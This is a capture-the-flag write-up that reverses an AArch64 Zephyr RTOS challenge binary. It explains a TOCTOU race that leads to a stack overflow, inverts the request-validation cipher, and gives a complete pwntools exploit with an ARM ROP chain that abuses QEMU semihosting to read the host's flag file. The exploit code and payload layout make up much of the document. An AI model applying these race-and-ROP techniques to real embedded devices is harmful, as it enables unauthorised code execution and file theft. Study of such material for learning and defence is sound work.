---
title: "r37_5ervic3"
author: "s0g3king"
date: 2026-12-12
categories: ["Pwn", "niteCTF 2026"]
tags: ["aarch64", "arm rop", "toctou", "race condition", "semihosting", "zephyr"]
partial_solve: false
used_ai: false
---

## Challenge

Given: `zephyr.elf`, `run.sh`, a fake `flag.txt`, and
`ncat --ssl asadasd.challsb.nitectf.com 1337`.

## Recon

`zephyr.elf` is a statically linked **AArch64 Zephyr RTOS** image with symbols
and debug info. `run.sh` boots it bare-metal under QEMU:

```sh
qemu-system-aarch64 -cpu cortex-a53 -machine virt,secure=on,gic-version=3 \
    -nic none -display none -serial stdio -semihosting -kernel zephyr.elf
```

Note the `-semihosting` flag, it becomes important later. There's no OS, no
libc, no ASLR and no stack canary, so every address in the ELF is the real
address at runtime.

### The decoy `win`

There's a `win` function, and the first thing `main` does is maybe call it:

```asm
main:
  ...
  adrp x0, 0x40056000
  ldr  w0, [x0, #216]          ; keep_win (0x400560d8)
  cbz  w0, 1f                  ; if (!keep_win) skip
  bl   win
1:
  ...                          ; print "r37_5ervic3: send request", start the threads
```

`win` decrypts 0x2e bytes of `enc_flag` with a rolling byte key and `printk`s
the result:

```asm
win:
  adrp x4, 0x4000a000
  add  x4, x4, #0x64           ; x4 = enc_flag (0x4000a064)
  ldrb w0, [flag_key]          ; key = 0x5a
  add  x1, sp, #0x10           ; out buffer
  mov  x2, #0                  ; i = 0
  mov  w5, #0x1f
loop:
  ldrb w3, [x4, x2]            ; c = enc_flag[i]
  eor  w3, w0, w3              ; c ^= key
  mul  w0, w0, w5              ; key = key * 31
  strb w3, [x2, x1]            ; out[i] = c
  add  x2, x2, #1
  and  w0, w0, #0xff
  cmp  x2, #0x2e
  add  w0, w0, #7              ; key = (key * 31 + 7) & 0xff
  and  w0, w0, #0xff
  b.ne loop
  ...
  bl   printk                  ; printk("flag%s", out)
  mov  x0, #-1
  bl   k_sleep                 ; sleep forever   <-- 0x4000150c, used later
  b    .-8
```

That's easy to undo statically:

```python
enc = data[off:off + 0x2e]    # enc_flag
key = 0x5a
flag = bytearray()
for c in enc:
    flag.append(c ^ key)
    key = (key * 0x1f + 7) & 0xff
```

which gives `nite{claudetheftauto_aint_real_like_this_flag}`. It's fake.
`keep_win` is a `.bss` int that nothing ever writes, so `win` never
runs and the string in `enc_flag` is just bait. The real flag only exists as
`flag.txt`, so we need a way to read files.

### The threads

After that, `main` starts two threads:

- **`reader`** reads bytes from the UART into a global buffer `req`
  (`0x400560dc`). It keeps at most `0x100` bytes. On `\n`/`\r` it stores the
  length in `req+256`, sets a "ready" flag in `req+260`, and starts writing
  at index 0 again.
- **`service`** waits for the ready flag, then processes `req`.

The bug in `service` stood out pretty quickly. Here it is cleaned up:

```c
void service(void) {
    while (!req.ready) k_sleep(1);

    int len = req.len;
    if (len > 0x40) { printk("rejected"); return; }
    printk("accepted");

    if (len != 0x28 || !validate_request(req.buf, len))
        return;

    // "processing": ~400ms busy-wait, RE-READING req.len every iteration
    for (int i = 100; i && req.len == 0x28; i--)
        k_busy_wait(4000);

    handle_request(req.len);                 // <-- length read again, never re-checked
}

static void handle_request(int len) {
    char buf[64];
    memcpy(buf, req.buf, len);               // len is whatever req.len is NOW
    ...
}
```

That gives us two bugs:

1. **TOCTOU.** `len` is checked against `0x40`, but after a valid request it is
   read again from the global *while the reader thread is still running*. If we
   send a second line during the busy-wait, `req.len` and `req.buf` both get
   replaced, and `handle_request` does `memcpy(buf[64], req, 250)`.
2. That `memcpy` is a **stack overflow** into a 64-byte buffer.

Spotting the race was the easy part. The race only opens after
`validate_request` passes, so to get into the busy-wait at all we need a
40-byte request that validates. Reversing that took longer than it should have (skill issue).

### validate_request

```asm
validate_request:                     ; x0 = req, w1 = len
  cmp  w1, #0x28
  b.ne fail                           ; must be exactly 40 bytes
  adrp x9, 0x40009000
  add  x9, x9, #0x3b8                 ; x9  = TARGET (0x400093b8)
  mov  x8, x0                         ; x8  = cursor into req
  add  x12, x0, #0x28                 ; x12 = end of req
  stp  x29, x30, [sp, #-32]!
  mov  w10, #0xdef0
  movk w10, #0x9abc, lsl #16          ; ky = 0x9abcdef0
  mov  w11, #0x5678
  movk w11, #0x1234, lsl #16          ; kx = 0x12345678
block:
  ldp  w1, w0, [x8]                   ; a, b = next 8 bytes of req
  stp  w1, w0, [sp, #24]              ; copy them to the stack...
  add  x0, sp, #0x18
  add  x1, sp, #0x1c
  bl   mix_block                      ; ...and mix_block(&a, &b) in place
  ldr  w0, [sp, #24]
  eor  w11, w11, w0                   ; kx ^= a
  ldr  w0, [sp, #28]
  eor  w10, w10, w0                   ; ky ^= b
  ldr  w0, [x9]
  ror  w11, w11, #16                  ; kx = ror(kx, 16)
  cmp  w0, w11                        ; TARGET[2i] == kx ?
  ror  w10, w10, #24                  ; ky = ror(ky, 24)
  b.ne fail
  ldr  w0, [x9, #4]
  cmp  w0, w10                        ; TARGET[2i+1] == ky ?
  b.ne fail
  add  x8, x8, #8                     ; next block
  add  x9, x9, #8
  cmp  x8, x12
  b.ne block
  mov  w0, #1                         ; all 5 blocks matched -> valid
  ...
```

So the request is 5 blocks of two `u32`s (`a`, `b`). For block `i`:

1. `(a, b) = mix_block(a, b)`
2. `kx = ror(kx ^ a, 16)`, `ky = ror(ky ^ b, 24)`
3. check `(kx, ky) == (TARGET[2i], TARGET[2i+1])`

The detail that's easy to miss is that `w11`/`w10` are **never reset**. The
key for the next block is the value that was just compared, so after block `i`
the running key is just `TARGET[2i], TARGET[2i+1]`. That means every block can
be solved on its own. Nothing chains through our input.

`mix_block` is 8 rounds that read round keys from `RK0` (`0x40009400`) and
`RK1` (`0x400093e0`):

```asm
mix_block:                            ; x0 = &a, x1 = &b
  ldr  w2, [x0]                       ; a
  ldr  w3, [x1]                       ; b
  ...                                 ; x6 = RK0, x5 = RK1, x4 = 0
round:
  ldr  w7, [x6, x4]                   ; RK0[i]
  ror  w2, w2, #27                    ; a = rol(a, 5)     (ror 27 == rol 5)
  add  w2, w2, w3                     ; a += b
  eor  w2, w2, w7                     ; a ^= RK0[i]
  ldr  w7, [x5, x4]                   ; RK1[i]
  eor  w3, w2, w3, ror #25            ; b = a ^ rol(b, 7)
  add  x4, x4, #4
  cmp  x4, #0x20
  ror  w2, w2, #29                    ; a = rol(a, 3)
  add  w2, w2, w3                     ; a += b
  eor  w2, w2, w7                     ; a ^= RK1[i]
  eor  w3, w2, w3, ror #21            ; b = a ^ rol(b, 11)
  b.ne round
  str  w2, [x0]
  str  w3, [x1]
  ret
```

In Python:

```python
def mix_block(a, b):
    for i in range(8):
        a = (rol32(a, 5) + b & 0xffffffff) ^ RK0[i]
        b = a ^ rol32(b, 7)
        a = (rol32(a, 3) + b & 0xffffffff) ^ RK1[i]
        b = a ^ rol32(b, 11)
    return a, b
```

Every step can be undone. Xor with a key is its own inverse, `a += b` is
undone with `a -= b` because `b` is already known at that point, and a rotate
is undone by rotating the other way. So we run the rounds backwards:

```python
def unmix_block(a, b):
    for i in reversed(range(8)):
        b = ror32(b ^ a, 11)
        a = ror32((a ^ RK1[i]) - b & 0xffffffff, 3)
        b = ror32(b ^ a, 7)
        a = ror32((a ^ RK0[i]) - b & 0xffffffff, 5)
    return a, b
```

To build block `i`, undo step 2 to get the value `mix_block` has to output,
then unmix it:

```python
x = rol32(TARGET[2*i],   16) ^ kx
y = rol32(TARGET[2*i+1], 24) ^ ky
a, b = unmix_block(x, y)
kx, ky = TARGET[2*i], TARGET[2*i+1]
```

Send the 40 bytes, pass `validate_request` check, and we have ~400ms to send the overflow.

## Exploit

### How ROP on AArch64 is different

First time exploiting on ARM, so had to learn some things.

The overflow doesn't behave the way it would on x86, so here's the short
version of what's different.

- `bl func` puts the return address in a register, **x30 (LR)**, not on the
  stack. `ret` just jumps to x30.
- A non-leaf function saves LR in its prologue, **at the bottom of its own
  frame**, *below* its local buffers:

```asm
handle_request:
  stp  x29, x30, [sp, #-80]!   ; saved FP/LR at sp+0 / sp+8
  add  x0, sp, #0x10           ; buf = sp+16 (64 bytes)
  bl   memcpy
  ldp  x29, x30, [sp], #80     ; restores its OWN LR, which we can't reach
  ret
```

The overflow writes upwards and never touches `handle_request`'s saved LR.
`handle_request` returns into `service` normally. What we overwrite is
**`service`'s** frame, which sits directly above:

```text
 low
 ┌─────────────────────────┐ <- sp (handle_request)
 │ x29, x30                │   untouched
 ├─────────────────────────┤ buf+0
 │ buf[64]                 │   payload[0:64]    (semihosting param blocks + "flag.txt")
 ├─────────────────────────┤ buf+64  = service's sp
 │ service x29             │   payload[64:72]
 │ service x30             │   payload[72:80]   = service_escape   <-- hijack
 │ x19, x20, x21, pad      │   payload[80:112]
 ├─────────────────────────┤ buf+112 = sp after service returns
 │ ROP chain               │   payload[112:184]
 └─────────────────────────┘
 high
```

`service`'s epilogue is our first "gadget":

```asm
ldr  x21, [sp, #32]
ldp  x19, x20, [sp, #16]
ldp  x29, x30, [sp], #48     ; x30 = service_escape, sp = buf+112
ret
```

So on ARM the hijack fires **one function late**, when the *caller* returns.
And the equivalent of x86's `pop; ret` is any code that loads x30 from the
stack and then does `ret`.

### The gadget: service_escape

The binary has a very convenient function in it:

```asm
service_escape:
  ldp  x0, x1, [sp], #16    ; pop x0, x1
  ldr  x9, [sp], #8         ; pop x9
  hlt  #0xf000              ; AArch64 semihosting trap
  mov  x30, x9              ; LR = next gadget
  ret
```

`hlt #0xf000` is the **semihosting** call. Because QEMU runs with
`-semihosting`, the *host* handles it: x0 is the operation number and x1 points
to a parameter block. That gives us file I/O on the host, which is where the
real `flag.txt` is.

Each call uses 24 bytes of stack, `[op][param ptr][next]`, and leaves `sp` at
the next triple, so they chain:

| x0  | op         | x1 → param block                  |
|-----|------------|-----------------------------------|
| `1` | SYS_OPEN   | `{ &"flag.txt", 0 /* "r" */, 8 }` |
| `6` | SYS_READ   | `{ handle 1, req+184, 0x40 }`     |
| `4` | SYS_WRITE0 | `req+184` (NUL-terminated string) |

The parameter blocks and the filename go in the first 64 bytes of the payload.
`handle_request` copies from the **global** `req`, so the payload also sits at
a fixed address (`0x400560dc`) and we never need a stack leak. All the pointers
point into `req`.

The last return address is `0x4000150c`, the `k_sleep(-1)` loop at the end of
`win`, so the thread parks there instead of crashing.

### Full exploit

```python
from pwn import *

p = process("./run.sh")
#p = remote('asdasd.challsb.nitectf.com', 1337, ssl=True)

elf = context.binary = ELF("./zephyr.elf")

RK0 = unpack_many(elf.read(elf.symbols["RK0"], 0x20), 32)
RK1 = unpack_many(elf.read(elf.symbols["RK1"], 0x20), 32)
TARGET = unpack_many(elf.read(0x400093b8, 0x28), 32)

def rol32(v, n):
    return rol(v, n, word_size=32)

def ror32(v, n):
    return ror(v, n, word_size=32)

def mix_block(a, b):
    for i in range(8):
        a = (rol32(a, 5) + b & 0xffffffff) ^ RK0[i];
        b = a ^ rol32(b, 7);
        a = (rol32(a, 3) + b & 0xffffffff) ^ RK1[i];
        b = a ^ rol32(b, 11);

    return a, b

def unmix_block(a, b):
    for i in reversed(range(8)):
        b = ror32(b ^ a, 11);
        a = ror32((a ^ RK1[i]) - b & 0xffffffff, 3);
        b = ror32(b ^ a, 7);
        a = ror32((a ^ RK0[i]) - b & 0xffffffff, 5);

    return a, b

def build_request():
    kx, ky = 0x12345678, 0x9abcdef0
    req = b""

    for i in range(5):
        x = rol32(TARGET[2 * i], 0x10) ^ kx
        y = rol32(TARGET[2 * i + 1], 0x18) ^ ky

        a, b = unmix_block(x, y)
        assert mix_block(a, b) == (x, y)

        req += p32(a) + p32(b)

        kx, ky = TARGET[2 * i], TARGET[2 * i + 1]

    return req

# stage 1: valid 0x28-byte request -> service enters the ~400ms busy-wait
payload = build_request()

log.info(f"request: {payload}")

p.recvuntil(b"send request")

p.sendline(payload)

p.recvuntil(b"accepted")

sleep(0.1)

# stage 2: overwrite req (and req.len = 250) during the busy-wait
REQ = elf.symbols["req"]
ESC = elf.symbols["service_escape"]

payload          = bytearray(250)
payload[0:24]    = p64(REQ + 48) + p64(0) + p64(0x8)      # sys_open name, mode r, len
payload[24:48]   = p64(1) + p64(REQ + 184) + p64(0x40)    # sys_read fd, buf, len
payload[48:57]   = b"flag.txt\x00"
payload[72:80]   = p64(ESC)                               # service's saved x30
payload[112:184] = flat(1, REQ, ESC,                      # SYS_OPEN
                        6, REQ+24, ESC,                   # SYS_READ
                        4, REQ + 184, 0x4000150c)         # SYS_WRITE0 -> go to win's sleep loop

payload = bytes(payload)

p.sendline(payload)

p.interactive()
```
